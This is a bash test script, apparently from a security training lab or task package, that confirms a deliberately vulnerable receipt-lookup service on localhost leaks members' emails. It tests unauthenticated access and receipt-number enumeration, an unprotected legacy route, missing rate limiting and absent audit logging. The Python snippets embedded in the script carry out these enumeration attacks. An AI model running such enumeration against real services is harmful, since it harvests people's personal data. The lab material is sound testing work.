#!/usr/bin/env bash
# main（脆弱性のある構成）で4つの層の不備が再現することを確かめる。
# 1件でも期待と違えば終了コード 1 で止まる。最後に ALL VULNERABILITY REPRODUCTION CHECKS PASSED を出す。
set -euo pipefail

cd "$(dirname "$0")/.."
PORT="${LAB_PORT:-23340}"
DIRECT_PORT="${LAB_DIRECT_PORT:-23341}"
BASE_URL="http://127.0.0.1:${PORT}"
SERVICE_ID="jusnity-receipt-lookup-lab"

psql_q() {
  docker compose exec -T db psql -U postgres -d lab_portal -v ON_ERROR_STOP=1 -q -t -A -c "$1"
}

echo "=== [0] Waiting for service readiness (${BASE_URL}/ready) ==="
ready_ok=0
for _ in $(seq 1 40); do
  resp="$(curl -fsS -m 2 "${BASE_URL}/ready" 2>/dev/null || true)"
  # service の識別子だけを見る（solution に当てたときも攻撃の段まで進むため）
  if printf '%s' "$resp" | python3 -c 'import sys,json; d=json.load(sys.stdin); sys.exit(0 if d.get("service")=="'"$SERVICE_ID"'" else 1)' 2>/dev/null; then
    ready_ok=1
    break
  fi
  sleep 1
done
if [[ "$ready_ok" -ne 1 ]]; then
  echo "ERROR: ${SERVICE_ID} did not become ready on ${BASE_URL} (another service on this port?)" >&2
  exit 1
fi

# 実行ごとに変わる目印：会員1（山田 太郎）の控えを1件足す
MARKER="probe-$(python3 -c 'import secrets; print(secrets.token_hex(6))')"
sql="INSERT INTO lab_receipts (member_id, job_title, status) VALUES (1, 'Probe job ${MARKER}', 'applied') RETURNING receipt_no;"
PROBE_NO="$(psql_q "$sql" | head -n 1 | /usr/bin/tr -d '[:space:]')"
if ! [[ "$PROBE_NO" =~ ^[0-9]+$ ]]; then
  echo "FAIL: could not insert probe receipt (got '${PROBE_NO}')" >&2
  exit 1
fi
AUDIT_BEFORE="$(psql_q "SELECT count(*) FROM lookup_audit_logs;" | /usr/bin/tr -d '[:space:]')"
ALERT_BEFORE="$(psql_q "SELECT count(*) FROM security_alerts;" | /usr/bin/tr -d '[:space:]')"
echo "probe receipt_no=${PROBE_NO} marker=${MARKER}"

echo "=== [1] Layer 1: receipt lookup without login / by another member returns the owner's email ==="
python3 - "$BASE_URL" "$PROBE_NO" "$MARKER" <<'PY'
import json, sys, urllib.request, urllib.error

base, probe_no, marker = sys.argv[1], sys.argv[2], sys.argv[3]

def get(path, token=None):
    req = urllib.request.Request(base + path)
    if token:
        req.add_header("Authorization", "Bearer " + token)
    try:
        with urllib.request.urlopen(req, timeout=5) as r:
            return r.status, r.read().decode("utf-8", "replace")
    except urllib.error.HTTPError as e:
        return e.code, e.read().decode("utf-8", "replace")

# 攻撃そのもの（未ログインでの照会・他の会員による照会）を先に確かめる
st, body = get("/api/receipts/" + probe_no)
if st != 200 or "taro.yamada@example.invalid" not in body or marker not in body:
    sys.exit("FAIL: expected unauthenticated lookup of probe receipt to return owner's email (status=%s)" % st)
st, body = get("/api/receipts/" + probe_no, "tok_member_sato")
if st != 200 or "taro.yamada@example.invalid" not in body:
    sys.exit("FAIL: expected another member (sato) to read yamada's receipt (status=%s)" % st)

# 受付番号を1ずつ変えるだけで、他の会員のメールアドレスが集まる
emails = set()
for no in range(100001, 100009):
    st, body = get("/api/receipts/%d" % no)
    if st != 200:
        sys.exit("FAIL: expected 200 for sequential receipt %d, got %s" % (no, st))
    emails.add(json.loads(body)["receipt"]["contact_email"])
if len(emails) != 7:
    sys.exit("FAIL: expected 7 distinct emails from 8 sequential receipts, got %d" % len(emails))
print("REPRODUCED [1]: unauthenticated / non-owner lookup leaked the owner's email; 8 sequential receipt numbers yielded %d distinct emails." % len(emails))
PY

echo "=== [2] Layer 2: the legacy status route has the same flaw ==="
python3 - "$BASE_URL" "$PROBE_NO" <<'PY'
import sys, urllib.request, urllib.error

base, probe_no = sys.argv[1], sys.argv[2]
try:
    with urllib.request.urlopen(base + "/api/v1/receipt-status?receipt_no=" + probe_no, timeout=5) as r:
        st, body = r.status, r.read().decode("utf-8", "replace")
except urllib.error.HTTPError as e:
    st, body = e.code, e.read().decode("utf-8", "replace")
if st != 200 or "taro.yamada@example.invalid" not in body:
    sys.exit("FAIL: expected legacy route to return owner's email without login (status=%s)" % st)
print("REPRODUCED [2]: legacy /api/v1/receipt-status also returned the owner's email without login.")
PY

echo "=== [3] Layer 3: direct app port is open and the gateway does not throttle bulk lookups ==="
direct_resp="$(curl -fsS -m 3 "http://127.0.0.1:${DIRECT_PORT}/ready" 2>/dev/null || true)"
if ! printf '%s' "$direct_resp" | python3 -c 'import sys,json; d=json.load(sys.stdin); sys.exit(0 if d.get("service")=="'"$SERVICE_ID"'" else 1)' 2>/dev/null; then
  echo "FAIL: expected direct app port ${DIRECT_PORT} to serve ${SERVICE_ID}" >&2
  exit 1
fi
python3 - "$BASE_URL" <<'PY'
import sys, urllib.request, urllib.error

base = sys.argv[1]
codes = []
for i in range(80):
    try:
        with urllib.request.urlopen(base + "/api/receipts/100001", timeout=5) as r:
            codes.append(r.status)
    except urllib.error.HTTPError as e:
        codes.append(e.code)
if codes.count(200) != 80:
    sys.exit("FAIL: expected all 80 rapid lookups to succeed on main, got %s" % sorted(set(codes)))
print("REPRODUCED [3]: direct port is reachable and 80 rapid lookups through the gateway all returned 200 (no throttling).")
PY

echo "=== [4] Layer 4: no lookup is recorded and no alert is raised ==="
AUDIT_AFTER="$(psql_q "SELECT count(*) FROM lookup_audit_logs;" | /usr/bin/tr -d '[:space:]')"
ALERT_AFTER="$(psql_q "SELECT count(*) FROM security_alerts;" | /usr/bin/tr -d '[:space:]')"
if [[ "$AUDIT_AFTER" != "$AUDIT_BEFORE" || "$ALERT_AFTER" != "$ALERT_BEFORE" ]]; then
  echo "FAIL: expected no new audit/alert rows on main (audit ${AUDIT_BEFORE}->${AUDIT_AFTER}, alerts ${ALERT_BEFORE}->${ALERT_AFTER})" >&2
  exit 1
fi
echo "REPRODUCED [4]: about 100 lookups (including sequential enumeration) left 0 audit rows and 0 alerts."
echo "ALL VULNERABILITY REPRODUCTION CHECKS PASSED"
